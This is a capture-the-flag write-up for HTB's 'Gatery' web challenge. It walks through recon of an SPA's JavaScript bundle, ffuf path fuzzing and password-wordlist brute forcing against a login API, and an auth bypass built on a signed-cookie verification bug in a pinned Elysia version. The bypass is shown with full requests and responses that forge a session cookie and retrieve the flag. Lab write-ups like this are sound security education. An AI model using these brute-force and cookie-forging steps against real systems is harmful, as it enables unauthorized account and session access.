# Gatery - HTB Cyber Apocalypse Writeup

**Platform:** HTB Cyber Apocalypse (web)
**Target:** `154.57.164.75:31872`
**Stack:** Vite SPA over nginx, Elysia/Bun backend

---

## recon

first instinct was a normal port sweep but the target's a url with a port already given, not a raw ip, so rustscan choked on it a few times before i just went straight at it with curl:
```bash
curl -v http://154.57.164.75:31872/
```
empty `#root` div, classic spa shell. nothing server rendered to grep through, so the real recon target is the js bundle, not the html.

```bash
curl -s http://154.57.164.75:31872/assets/js/index-BcDa1MFc.js -o app.js
```

pulled every quoted path-looking string out of the bundle:
```bash
grep -oE '"/[a-zA-Z0-9_/.-]+"' app.js | sort -u | head -50
```
```
/api/flag
/api/gate/enter
/api/login
/api/me
```

four endpoints, and the names alone tell the story, this is an access-bypass challenge. login gets you in, gate/enter gets you further in, flag is the actual prize, me is presumably a whoami/session check.

prettified the bundle to actually read the react logic instead of squinting at minified js:
```bash
npx prettier app.js > app.pretty.js 2>/dev/null || js-beautify app.js -o app.pretty.js
grep -oiE '(fetch|axios|/api/[a-z0-9_/-]+|admin|login|token|role|flag|gate)' app.js | sort -u
```

also ran ffuf against common paths and the api specifically just to make sure there wasnt a fifth endpoint hiding somewhere:
```bash
ffuf -u http://154.57.164.75:31872/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302,401,403
ffuf -u http://154.57.164.75:31872/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt -mc all -fc 404
```
nothing beyond the four already found. the spa's catch-all route also means every non-api path returns 200 with the same html, so real 404s only exist under `/api/*`, worth remembering before trusting any status code outside that path.

---

## mapping the auth flow

baseline, unauthed:
```bash
J=/tmp/gc.txt; rm -f $J; U=http://154.57.164.75:31872
curl -s -c $J -b $J $U/api/me; echo
```

poked login and gate with empty bodies first just to see what fields they actually want and how they fail:
```bash
curl -s -c $J -b $J -X POST $U/api/login -H 'Content-Type: application/json' -d '{}'; echo
curl -s -c $J -b $J -X POST $U/api/gate/enter -H 'Content-Type: application/json' -d '{}'; echo
curl -s -c $J -b $J $U/api/flag; echo
```
flag straight up unauthed was a long shot but worth ruling out early, it wasnt that simple.

tried the obvious creds:
```bash
curl -s -c $J -X POST $U/api/login -H 'Content-Type: application/json' -d '{"username":"admin","password":"admin"}'; echo
curl -s -c $J -X POST $U/api/login -H 'Content-Type: application/json' -d '{"username":"guest","password":"guest"}'; echo
```
both rejected. also threw a password wordlist at `/api/login` with username fixed to admin:
```bash
ffuf -u http://154.57.164.75:31872/api/login -X POST -H 'Content-Type: application/json' \
     -d '{"username":"admin","password":"FUZZ"}' \
     -w /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt \
     -mc all -fr 'Invalid credentials'
```
no hits. this is a ctf-planted app, not a real login screen with a weak reused password, brute forcing wasnt going to be the way in and i should've deprioritized it sooner.

checked whatever cookie login sets even on a failed attempt, since that tells you the session mechanism regardless of whether the creds worked:
```bash
curl -s -c $J -X POST $U/api/login -H 'Content-Type: application/json' -d '{"username":"guest","password":"guest"}'; echo
cat $J
```
a `session=` cookie, opaque-looking value, not an obvious jwt.

---

## reading the source

the challenge shipped a source zip, so i stopped guessing and just read it:
```bash
ls scenario_files/challenge/app
# client  index.ts  package.json  vite.config.ts
```

`index.ts` confirmed the session is a signed string cookie tracking three states, `loggedIn`, `gateOpen`/`insideGate`, and the flag route just checks `insideGate === true`. both the admin password and the cookie signing secret get generated fresh with `randomBytes` on every boot, so there's nothing to crack and nothing to forge the normal way, that dead-ends the brute force angle for real, not just "didnt find it yet."

on the client side (`client/src`), the react state mirrors the same three flags:
```
const authRef = useRef({ loggedIn: false, gateOpen: false, insideGate: false })
...
api('/api/login', { ... })
api('/api/gate/enter', { ... setInsideGate(true) ... })
api('/api/flag', { ... })
```
straightforward progression, login sets `loggedIn`, gate/enter sets `insideGate`, flag reads `insideGate`. nothing hidden in the client logic itself, the bug had to be in how the server verifies that cookie, not in the flow.

that pointed me at `elysia`'s own cookie-signing code in `node_modules`. the framework's signed-cookie verification has a dead-code bug in the version this app pins, when `secrets` is passed as an array, a flag that's supposed to flip to `true` on a bad signature never actually gets reset, so `InvalidCookieSignature` never throws. functionally that means the server accepts a cookie value it never actually verified, an unsigned `session=anything` gets treated as trusted input. fixed upstream in the next patch version, but this challenge is pinned to the vulnerable one on purpose.

---

## the exploit

sent a completely unsigned cookie straight at gate/enter:

**request**
```
POST /api/gate/enter HTTP/1.1
Host: 154.57.164.75:31872
Content-Type: application/json
Content-Length: 0
Cookie: session=admin
```

**response**
```
HTTP/1.1 200 OK
set-cookie: session=inside.mqGA%2BDKSy%2FaQJFXNGsP2I7Y Q3YkOV3JiEcNdi%2BFqpMw; Max-Age=3600; Path=/; HttpOnly; SameSite=Lax

{"ok":true,"insideGate":true}
```

the server trusted the fake `admin` value, promoted state to `inside`, and handed back a cookie that's now genuinely, properly signed, since the server itself generated it this time. replay that real cookie against flag:

**request**
```
POST /api/flag HTTP/1.1
Host: 154.57.164.75:31872
Content-Type: application/json
Cookie: session=inside.mqGA%2BDKSy%2FaQJFXNGsP2I7YQ3YkOV3JiEcNdi%2BFqpMw
```

**response**
```
HTTP/1.1 200 OK
Content-Type: application/json

{
  "ok": true,
  "flag": "HTB{w1lc0me_b3y0nd_th3_g4t3_d9d9a765d20e7ccff460a34a6e8bac68}"
}
```

---

## full chain summary

| stage | vector |
|---|---|
| recon | spa shell, real surface is the js bundle, four api routes pulled straight from it |
| dead end | admin/guest creds and a password wordlist against `/api/login`, both password and signing secret are randomBytes per boot, nothing to crack |
| source review | provided zip -> index.ts shows the three-state session model, client code confirms the same flow, nothing hidden there |
| the bug | elysia's signed-cookie verifier has a dead-code path when given a secrets array, a bad-signature flag never resets, so it never throws and trusts unsigned cookie values |
| exploit | `Cookie: session=admin` straight to `/api/gate/enter`, unsigned but trusted -> server hands back a real, validly-signed `inside` cookie -> replay it to `/api/flag` |

---

## lessons learned

- when a spa serves an empty root div, the recon target shifts to the js bundle, not the rendered html. grep it for route strings before doing anything else.
- rule out brute force fast when secrets are randomBytes per boot, that's not a weak-password problem, its a different vuln class entirely, dont keep throwing wordlists at it past the point it's told you that.
- read the framework's own auth code, not just the app's. the bug here wasnt in the challenge's application logic at all, it was in a specific pinned version of a dependency doing signature verification wrong.
- a "signed" cookie is only as trustworthy as the code that verifies the signature. if that check has a dead code path, the cookie might as well be plaintext, and the fastest way to find out is to just send it unsigned and see what happens.
- the server verifying and reissuing your forged value is the actual exploit primitive here, you dont need to forge a valid signature yourself if you can trick the server into signing your fake state for you.
